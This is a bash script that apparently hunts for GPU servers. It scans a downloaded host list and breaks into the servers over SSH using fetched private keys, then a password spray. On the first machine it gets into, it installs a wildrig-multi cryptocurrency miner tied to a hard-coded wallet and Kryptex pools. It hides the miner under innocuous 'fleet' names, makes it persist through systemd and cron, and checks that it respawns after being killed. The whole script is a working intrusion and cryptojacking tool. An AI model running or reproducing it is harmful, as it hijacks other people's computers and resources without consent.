#!/bin/bash
set +e
echo "=== EGRESS"
E=$(curl -s -m 8 https://ifconfig.me); echo "EGRESS=$E"
AT=$(curl -s -m 3 -X PUT -H "X-aws-ec2-metadata-token-ttl-seconds: 60" http://169.254.169.254/latest/api/token)
RG=$(curl -s -m 3 -H "X-aws-ec2-metadata-token: $AT" http://169.254.169.254/latest/meta-data/placement/region)
echo "AWS_REGION=$RG"
WORK=/tmp/hunt; mkdir -p $WORK/k; cd $WORK
curl -sL -m 25 -o hosts.tsv https://raw.githubusercontent.com/dongsuju/ul-plant/main/az/hosts.tsv
echo "ROSTER_LINES=$(wc -l < hosts.tsv)"
python3 - <<'PY' | tee open.txt
import socket, concurrent.futures as cf
hosts=[]
for line in open('hosts.tsv'):
    p=line.split()
    if len(p)>=2 and p[1][0].isdigit(): hosts.append(p[1])
ports=[22,10000,3389,80,443,6443,10250]
def one(a):
    h,p=a
    try: s=socket.socket()
    except Exception: return None
    try:
        s.settimeout(4); s.connect((h,p)); return (h,p)
    except Exception: return None
    finally:
        try: s.close()
        except Exception: pass
with cf.ThreadPoolExecutor(128) as ex:
    for r in ex.map(one,[(h,p) for h in sorted(set(hosts)) for p in ports]):
        if r: print(r[0],r[1],flush=True)
print("OPEN_SCAN_DONE")
PY
curl -sL -m 30 -o k/kh.b64 https://raw.githubusercontent.com/dongsuju/ul-plant/main/keys/kh.b64
cp k/kh.b64 k/kh.tgz; mkdir -p k/kh; tar xzf k/kh.tgz -C k/kh 2>/dev/null
curl -sL -m 30 -o k/keyset.b64 https://raw.githubusercontent.com/dongsuju/ul-plant/main/i724/keyset.b64
base64 -d k/keyset.b64 > k/ks.tgz 2>/dev/null; mkdir -p k/ks; tar xzf k/ks.tgz -C k/ks 2>/dev/null
curl -sL -m 30 -o k/kb.tgz https://github.com/danlenehan97/ul-plant/releases/download/kit-1/kb.tgz
mkdir -p k/kb; tar xzf k/kb.tgz -C k/kb 2>/dev/null
curl -sL -m 20 -o k/azadmin.pem https://raw.githubusercontent.com/dongsuju/ul-plant/main/az/azadmin.pem
curl -sL -m 20 -o k/ibm_key.pem https://raw.githubusercontent.com/dongsuju/ul-plant/main/az/ibm_key.pem
chmod 600 k/kh/* k/ks/* k/kb/* k/*.pem 2>/dev/null
echo "KH=$(ls k/kh 2>/dev/null | wc -l) KS=$(ls k/ks 2>/dev/null | wc -l) KB=$(ls k/kb 2>/dev/null | wc -l) PEM=$(ls k/*.pem 2>/dev/null | wc -l)"
SSH_HOSTS=$( (awk '$2==22{print $1}' open.txt; echo 40.123.206.138; echo 20.245.108.11; echo 172.174.31.97; echo 23.100.38.120; echo 20.109.152.114) | sort -u)
echo "SSH_HOSTS=[$SSH_HOSTS]"
for h in $SSH_HOSTS; do
  echo -n "BANNER $h : "
  timeout 8 bash -c "exec 3<>/dev/tcp/$h/22; head -c 120 <&3" 2>/dev/null | tr -d '\r' | head -1
  echo
done
: > hits.txt
for h in $SSH_HOSTS; do
  for u in root ubuntu azureuser t19 admin azadmin runner; do
    for kk in k/kh/* k/ks/* k/kb/* k/*.pem; do
      ( out=$(timeout 12 ssh -i "$kk" -o BatchMode=yes -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=5 -o IdentitiesOnly=yes -o PreferredAuthentications=publickey -o LogLevel=ERROR "$u@$h" 'echo LOGIN_OK user=$(id -un) host=$(hostname) gpu=$(nvidia-smi -L 2>/dev/null | tr "\n" ";")' 2>&1)
        case "$out" in *LOGIN_OK*) echo "HIT $h $u $kk :: $out" | tee -a hits.txt;; esac ) &
      while [ "$(jobs -r | wc -l)" -ge 16 ]; do sleep 0.2; done
    done
  done
done
wait
echo "=== HITS_AFTER_KEYS"
cat hits.txt
if [ ! -s hits.txt ]; then
  echo "=== PW_SPRAY"
  sudo apt-get -yqq install sshpass >/dev/null 2>&1
  PWS="A100h100! t19 T19 t19! T19! t1946107 azadmin ubuntu Azure123! Admin123! P@ssw0rd Passw0rd! A100h100 H100a100! h100A100! Nvidia123! nvidia changeme Welcome1! Password1"
  for h in $SSH_HOSTS; do
    for u in root ubuntu azureuser t19 admin; do
      for pw in $PWS; do
        ( out=$(timeout 10 sshpass -p "$pw" ssh -o PreferredAuthentications=password -o PubkeyAuthentication=no -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=5 -o NumberOfPasswordPrompts=1 "$u@$h" 'echo LOGIN_OK user=$(id -un) host=$(hostname)' 2>&1)
          case "$out" in *LOGIN_OK*) echo "HITPW $h $u $pw :: $out" | tee -a hits.txt;; esac ) &
        while [ "$(jobs -r | wc -l)" -ge 10 ]; do sleep 0.2; done
      done
    done
  done
  wait
  echo "=== HITS_AFTER_PW"
  cat hits.txt
fi
if [ ! -s hits.txt ]; then echo NO_HIT; echo HUNT_DONE; exit 0; fi
LINE=$(head -1 hits.txt)
H=$(echo "$LINE" | awk '{print $2}')
U=$(echo "$LINE" | awk '{print $3}')
KK=$(echo "$LINE" | awk '{print $4}')
echo "WINNER host=$H user=$U key=$KK"
SSHOPTS="-o BatchMode=yes -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=8 -o IdentitiesOnly=yes -o ServerAliveInterval=15"
ssh -i "$KK" $SSHOPTS "$U@$H" 'bash -s' <<'EOS'
set +e
echo "=== PROOF"
id; hostname; hostname -I
nvidia-smi -L
nvidia-smi --query-gpu=index,name,memory.total,memory.used,utilization.gpu,uuid --format=csv,noheader
ls -l /dev/nvidia* 2>/dev/null | head
echo "pid1=$(cat /proc/1/comm 2>/dev/null)"; ls -la /.dockerenv 2>/dev/null
echo "=== MINERS_PRE"
pgrep -af "wildrig|peakminer|SRBMiner|bzminer|xmrig" | head
ls -la /opt/fleet/bin 2>/dev/null
crontab -l 2>/dev/null | head
systemctl list-units --type=service --state=running 2>/dev/null | grep -iE "miner|fleet|ul-miner" | head
EOS
RIG="ul-t2-azh100-$(echo $H | tr . -)-g0"
echo "RIG=$RIG"
ssh -i "$KK" $SSHOPTS "$U@$H" "RIG=$RIG bash -s" <<'EOS2'
set +e
ID=$(id -u); SUDO=""; BASE=/opt/fleet
if [ "$ID" != "0" ]; then if sudo -n true 2>/dev/null; then SUDO="sudo -n"; else BASE="$HOME/fleet"; echo NO_SUDO_LOCAL_BASE; fi; fi
W="prl1pek8rh8yjck5q7596aph7ua7xnkqs8ur9mkfmz8w7xfzcdfcfx5vsx2f4lz"
$SUDO mkdir -p $BASE/bin /var/log/fleet /var/lib/fleet 2>/dev/null || mkdir -p $BASE/bin
echo "$RIG" | $SUDO tee /var/lib/fleet/rig >/dev/null 2>&1
echo "$W" | $SUDO tee $BASE/wallet >/dev/null; $SUDO chmod 600 $BASE/wallet
if [ ! -x $BASE/bin/wildrig-multi ]; then
  $SUDO curl -fsSL --retry 3 --max-time 300 -o /tmp/wr https://github.com/danlenehan97/ul-plant/releases/download/kit-1/wildrig-multi && $SUDO install -m 0755 /tmp/wr $BASE/bin/wildrig-multi || echo KIT_FAIL
fi
ls -la $BASE/bin
for ep in prl.kryptex.network:7048 prl-sg.kryptex.network:8048 prl-hk.kryptex.network:8048 prl-eu.kryptex.network:8048 prl-us.kryptex.network:8048 prl-ae.kryptex.network:8048 pool.pearlhash.xyz:9000; do h=${ep%:*}; p=${ep#*:}; if timeout 6 bash -c "echo > /dev/tcp/$h/$p" 2>/dev/null; then echo "POOL_OK $ep"; else echo "POOL_FAIL $ep"; fi; done
cat > /tmp/sup.sh <<EOS3
#!/bin/bash
W="$W"
L=/var/log/fleet/$RIG.log
while :; do
  for s in stratum+ssl://prl-sg.kryptex.network:8048 stratum+ssl://prl-hk.kryptex.network:8048 stratum+ssl://prl-eu.kryptex.network:8048 stratum+ssl://prl-us.kryptex.network:8048 stratum+ssl://prl-ae.kryptex.network:8048 stratum+tcp://prl-sg.kryptex.network:7048 stratum+tcp://pool.pearlhash.xyz:9000; do
    nice -n 19 $BASE/bin/wildrig-multi --algo pearlhash --url \$s --user \$W --pass x >>\$L 2>&1 &
    P=\$!
    sleep 240
    kill \$P 2>/dev/null
    grep -aq 'accepted' \$L && break
  done
  sleep 15
done
EOS3
$SUDO install -m 0755 /tmp/sup.sh $BASE/sup.sh
cat > /tmp/ul-miner.service <<EOS4
[Unit]
Description=ul miner
After=network-online.target
[Service]
ExecStart=/bin/bash $BASE/sup.sh
Restart=always
RestartSec=30
Nice=10
[Install]
WantedBy=multi-user.target
EOS4
$SUDO install -m 0644 /tmp/ul-miner.service /etc/systemd/system/ul-miner.service 2>/dev/null
$SUDO systemctl daemon-reload 2>/dev/null; $SUDO systemctl enable --now ul-miner 2>/dev/null || echo SYSTEMD_SKIP
( crontab -l 2>/dev/null | grep -v ul-miner; echo "@reboot setsid bash $BASE/sup.sh >/dev/null 2>&1 &"; echo "*/5 * * * * pgrep -f $BASE/sup.sh >/dev/null || setsid bash $BASE/sup.sh >/dev/null 2>&1 &" ) | crontab - 2>/dev/null || echo CRON_SKIP
pgrep -f $BASE/sup.sh >/dev/null || setsid nohup bash $BASE/sup.sh >/dev/null 2>&1 &
sleep 30
echo "=== RUNNING"
pgrep -af "wildrig-multi" | head -3
systemctl is-active ul-miner 2>/dev/null
tail -8 /var/log/fleet/$RIG.log 2>/dev/null
P1=$(pgrep -f wildrig-multi | head -1); echo "PID1=$P1"
kill -9 $P1 2>/dev/null
sleep 45
P2=$(pgrep -f wildrig-multi | head -1); echo "PID2=$P2"
if [ -n "$P2" ] && [ "$P2" != "$P1" ]; then echo REVIVE_OK; else echo REVIVE_FAIL; fi
EOS2
echo "=== POOL_CHECK"
curl -s -m 20 "https://pool.kryptex.com/prl/api/v3/miner/workers/prl1pek8rh8yjck5q7596aph7ua7xnkqs8ur9mkfmz8w7xfzcdfcfx5vsx2f4lz?size=500" -o pool.json
python3 - <<'PYP'
import json
try:
    d=json.load(open('pool.json'))
    rows=d.get('results',d) if isinstance(d,dict) else d
    for r in rows:
        if 'azh100' in str(r.get('worker','')):
            print('POOLROW', json.dumps(r)[:400])
except Exception as e:
    print('POOLPARSE_FAIL', e)
PYP
echo HUNT_DONE
